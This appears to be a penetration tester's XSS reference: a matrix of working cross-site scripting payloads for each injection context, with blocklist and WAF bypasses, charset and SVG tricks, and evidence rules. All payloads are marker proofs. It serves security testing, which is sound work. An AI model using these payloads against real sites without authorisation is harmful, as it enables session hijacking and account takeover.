# XSS — Context Payload Matrix

Use after `reflected.md` has told you *where* the input lands. Every payload below is a **marker proof**: it sets a unique value or calls `print`/`console.log`, never reads cookies or storage and never leaves the page. Replace `MARK` with a unique per-probe id. Gated stored/blind delivery: `stored.md`.

## Method

1. Send a benign tracer (`xQz7<'">` ) and record, per reflection, **context** (table below), **encoding applied** (which of `< > " ' ` \ & /` survive raw, entity-encoded, backslash-escaped or stripped) and **response `Content-Type`**.
2. Pick the smallest breakout for the surviving characters. A single surviving `<` in an HTML-body context is enough; a surviving quote only in an attribute context needs an event handler or a `javascript:` URL.
3. Confirm execution in a real browser (DOM marker or `print()` dialog in a headless session), not by reading the response: a payload present in the body that a browser would not execute (non-HTML `Content-Type`, `nosniff`, inside a comment or a `<textarea>`/`<title>`/`<noscript>` RCDATA/RAWTEXT element) is **not** XSS.
4. Negative control: send the same payload with the breakout character removed. If it still "fires", the sink was already executable and you have the wrong root cause.

## Context table

| Context | Needs | Payload shapes |
|---|---|---|
| HTML body | `<` | `<img src=x onerror=print()>` · `<svg onload=print()>` · `<details open ontoggle=print()>` · `<body onpageshow=print()>` |
| Inside `<textarea>`, `<title>`, `<style>`, `<xmp>`, `<noscript>`, `<iframe>`-body, `<select>`/`<option>` | close the element first | `</textarea><svg onload=print()>` · `</title><svg onload=print()>` · `</style><svg onload=print()>` · `"></select><img src=x onerror=print()>` (Chromium and Firefox also run the `<img>` with the `<select>` left open: try that where `</select>` is filtered) |
| Double-quoted attribute | `"` | `" autofocus onfocus=print() x="` · `"><svg onload=print()>` |
| Single-quoted / unquoted attribute | `'` / whitespace | `' autofocus onfocus=print() x='` · `x onmouseover=print()` |
| Attribute with `<` and quotes both encoded | none of those | only attributes the browser executes on their own: a controlled `href`/`src`/`action`/`formaction`/`data`/`srcdoc` value (see URL row), or a *new* attribute if the encoder misses whitespace/`/`: `/onfocus=print()/autofocus/` |
| `href` / `src` / `action` / `formaction` | `javascript:` allowed, or whole value controlled | `javascript:print()` · `JaVaScRiPt:print()` · `java&Tab;script:print()` (tab/newline stripped by the URL parser) · `data:text/html,<svg onload=print()>` (top-level navigation to `data:` is blocked in current browsers; works only in same-origin iframe/`<object>` contexts) · `<iframe srcdoc="&lt;svg onload=print()&gt;">` (srcdoc is HTML-entity-decoded once, so the inner markup must be entity-encoded inside the attribute) |
| Attribute on an element that is never drawn (`<link rel=canonical>`, `<meta>`, `display:none`; `<input type=hidden>` in Firefox, not in Chromium), `<` encoded | quote | `'accesskey='x'onclick='print()`; fires on the victim's key press: Alt+Shift+X (Firefox), Alt+X (Chrome, Edge on Windows/Linux), Control+Option+X (macOS). Report it as needing that key |
| Inline `<script>` JS string | quote or `</script>` | `';print();//` · `\';print();//` (when the app escapes `'` by adding `\` but not `\`) · `</script><svg onload=print()>` |
| JSON response that the client passes to `eval` | `\` not escaped | `\"-print()}//` (the server writes `\\"`, so your quote closes the string); `\"-print()})//` where the client wraps the body, `eval('(' + body + ')')` |
| JS template literal | `${` | `${print()}` |
| JS number / identifier position | none (no quotes) | `1;print()` · `1-print()-1` |
| JSON embedded in `<script>` | `</script>` | `"</script><svg onload=print()>` (HTML parser ends the block before JSON parsing) |
| JavaScript event-handler attribute value (`onclick="f('USER')"`) | HTML-entity decoding happens before JS | `&#x27;);print();//` (encoder escaped `'` for JS but the attribute decodes entities first) |
| HTML comment | `-->` | `--><svg onload=print()>` · `--!><svg onload=print()>` |
| CSS value / `<style>` block | `</style>` or `}` | `</style><svg onload=print()>`; CSS-only exfiltration is `skill_ref('web-client-side', 'xss-html-css')` |
| `Location`/`Refresh`/`Set-Cookie`-style header reflection | CR/LF | → `skill_ref('web-injection-http', 'crlf-splitting')`; a header value reflected without CRLF only matters if the response is HTML |

## Tag/event alternatives when a blocklist hits `script`, `onerror`, `alert` or parentheses

- Tags that need no user gesture: `<svg onload>`, `<img onerror>`, `<body onload/onpageshow>`, `<iframe onload>`, `<video><source onerror>`, `<audio src onerror>`, `<input autofocus onfocus>`, `<details open ontoggle>`, `<marquee onstart>`, `<link rel=stylesheet onerror>`, `<object data=x onerror>`, `<svg><animatetransform onbegin=print()>`.
- Gesture-needed tags (report as needing interaction): `onclick`, `onmouseover`, `onpointerenter` on a full-viewport element, `<a href=javascript:...>`.
- No parentheses: `` print`1` `` (tagged template), `onerror=print;throw 1`, `location=name` with `window.name` set by the opener (cross-origin delivery; the payload is carried by the attacker page, so the proof requires a hosting page you control), `[1].map(print)`.
- Case/whitespace: `<ScRiPt>`, `<svg/onload=print()>`, `<svg\x0Conload=print()>` (form feed accepted as separator), `<img src=x onerror=print()//` (unterminated tag completed by the next `>` in the page).
- Recursive/non-recursive filters, HPP, and encoding layers: see `reflected.md`; encoding differentials (Unicode normalization, charset, double decode): `skill_ref('web-injection-other', 'unicode-parser-differentials')`.
- An `innerHTML` sink that refuses `=`, spaces and handlers: `<selectedcontent>` (`sanitizers-mxss.md`).

### A filter that lets some tags and events through

**Assumption:** the block list or allow-list names every tag and handler that runs script.
**Signal:** `<img onerror>` or `<script>` is refused or stripped while other markup lands.
**Test:** find what passes before writing payloads, within the request rate: send `<TAG>` for each HTML and SVG element name, then for a kept tag `<TAG EVENT=1>` for each `on…` name, SVG ones such as `onbegin` included. Build from what passes:
- every known tag refused: a made-up tag takes global handlers. `<xss id=x tabindex=1 onfocus=print()>`, with `#x` ending the URL to focus it;
- `svg` and `animatetransform` kept: `<svg><animatetransform onbegin=print()>`;
- only `body` with `onresize`: resize it from a frame, `<iframe src="https://target.example/?q=%3Cbody%20onresize%3Dprint()%3E" onload="this.style.width='100px'"></iframe>` (the target must allow framing);
- every handler and `href` refused: animate the `href` (§ SVG and MathML).

**Proof:** the marker runs from a URL the victim only has to open; the animated `href` also needs a click, so report it with that step.

### No call syntax, or nothing the filter reads as code

**Assumption:** a filter that removes parentheses, quotes, spaces or backticks, or reads only attribute values and script bodies, stops a call with an argument. An event object is coerced to a string you define, a handler property is a function slot, `using` calls `Symbol.dispose`, and the lowercased tag name is readable as `localName`.
**Signal:** markup lands and handlers are allowed, but the call is rejected.
**Where:** WAF rules, character blocklists, length limits, inline-handler CSP.
**Test:**
- `<img src=x onerror="Event.prototype.__proto__=['xss'];self.onload=alert">`
- `<svg/onload=return{}.__proto__.toString=onload,onpageshow=alert,1>` (no spaces, quotes, parentheses, brackets or arrows)
- chosen argument: `<x tabindex=0 autofocus onfocus="/./.__proto__[Symbol.match]=eval;[].__proto__[Symbol.dispose]=''.match;using x=['alert\x281\x29']">`
- code in the tag name: `<JAVASCRIPT:ALERT(1) onfocus=location=localName autofocus contenteditable>`

**Proof:** the dialog shows your value, with the exact bytes the filter accepted.
**Not it:** `alert&lpar;1&rpar;` or `%28` in a `javascript:` URL, which are ordinary parentheses after decoding (useful only against a filter that skips that decode).
**Siblings:** `getAttributeNode('onfocus').value`, `setHTMLUnsafe(localName+title)`, `location=name`.

## A page read as ISO-2022-JP

**Assumption:** the server's escaping and the browser read the same characters. The escape sequences of ISO-2022-JP change what later bytes mean, and the server escapes as if they were ASCII.
**Signal:** a page already served as `iso-2022-jp`; a parameter that ends up in the `charset` of `Content-Type`; or an injectable `<meta charset>` on a page whose header names none. Your value sits in a JS string or quoted attribute that only quote or backslash escaping protects.
**Where:** Japanese-language and legacy pages, export or preview routes with an encoding parameter, routes that set `Content-Type` by hand.
**Test** (your own browser, the charset set by one of the three routes):
- JS string: `?q=%1b(J%22;print()//`. After `ESC ( J` byte `0x5C` reads as `¥`, so the server's `\"` leaves the quote live.
- Attribute: `%1b$B` reads the following bytes in pairs until `%1b(B`, swallowing the closing quote; a later reflected value that starts with `%1b(B` then lands inside the attribute.

**Proof:** `document.characterSet` is `ISO-2022-JP` and the marker runs; the same request without the `ESC` bytes stays inert.
**Not it:** a missing charset alone: Chromium 159 and Firefox 162 read such a page as windows-1252 (Safari: test); another charset in the header, which wins over `<meta>`; `0x1B` stripped or rejected; quotes output as entities.
**Siblings:** GBK and Shift-JIS lead bytes (`skill_ref('web-injection-other', 'unicode-parser-differentials')`).

## SVG and MathML

- Inline SVG in HTML parses as foreign content: `<svg><script>print()</script></svg>` executes; `<svg><a xlink:href="javascript:print()"><text x=0 y=20>click</text></a></svg>` needs a click.
- Handlers and `href` refused, `<svg><a><animate>` kept: `<svg><a><animate attributeName=href values=javascript:print() /><text x=20 y=20>Click me</text></a></svg>` sets the link after the filter has run; needs a click.
- `<svg>` served as `image/svg+xml` (upload, `Content-Type` controlled response, or a standalone `.svg` URL opened as a document) runs inline `<script>` and `onload` with the **serving origin's** privileges; the same SVG loaded through `<img>` does not run script. Test both delivery modes and record which one the app uses (`stored.md` for uploads).
- `<math><mi xlink:href="javascript:print()">x</mi></math>` and `<math href=...>` execute in some engines only; treat MathML payloads as browser-matrix-specific and record the engine.
- Mutation behaviour (`<svg>`/`<math>` inside `<table>`/`<select>`/`<template>`, namespace confusion) matters only when a sanitizer sits in the path → `sanitizers-mxss.md`.

## Content-Type, JSON and sniffing

- A JSON/`text/plain`/`application/octet-stream` response is not an XSS sink unless something makes the browser render it as HTML. Check: `X-Content-Type-Options: nosniff` present? `Content-Type` missing or a generic type? Is the URL navigable (GET, no custom header needed)? Can the `Content-Type` be influenced (`?format=html`, `Accept: text/html`, extension in the path, a file-upload MIME field)?
- Reflection in a JSON error page served as `text/html` (a framework default error page) is real XSS; the same bytes under `application/json` are not.
- JSONP callback names (`?callback=`): a reflected callback that allows `<`/`(`/`;` and is served as `text/html` or sniffable content is XSS; a callback restricted to `[A-Za-z0-9_.]` is not, but is a CSP-bypass gadget (`csp.md`).
- Response-header reflection (`X-Forwarded-Host`, `Referer`, `User-Agent`, cookie names) is XSS only when the page embeds that header value unencoded in HTML and the response is cacheable/deliverable to a victim: an attacker cannot make a victim's browser send an arbitrary `User-Agent`/`X-Forwarded-Host`, so header-only reflection needs a cache (`skill_ref('web-injection-http', 'cache-poisoning')`) or a request-splitting primitive to be reportable beyond self-XSS.
- File download/preview: `Content-Disposition: attachment` blocks rendering; `inline` or no header with HTML-looking content does not.

## Evidence and completion

Impact beyond the marker: `stored.md` § What an XSS may prove beyond a marker.

A reflected XSS finding is complete when it records: the request that carries the payload, the context and why the breakout works, the executed marker (screenshot or DOM readout) **in a current browser**, whether the vector is GET-deliverable to a victim, the active CSP and whether it permitted execution (`csp.md`), and the negative control. Payloads that only worked with the CSP absent, or only in a legacy browser, say so in the severity.
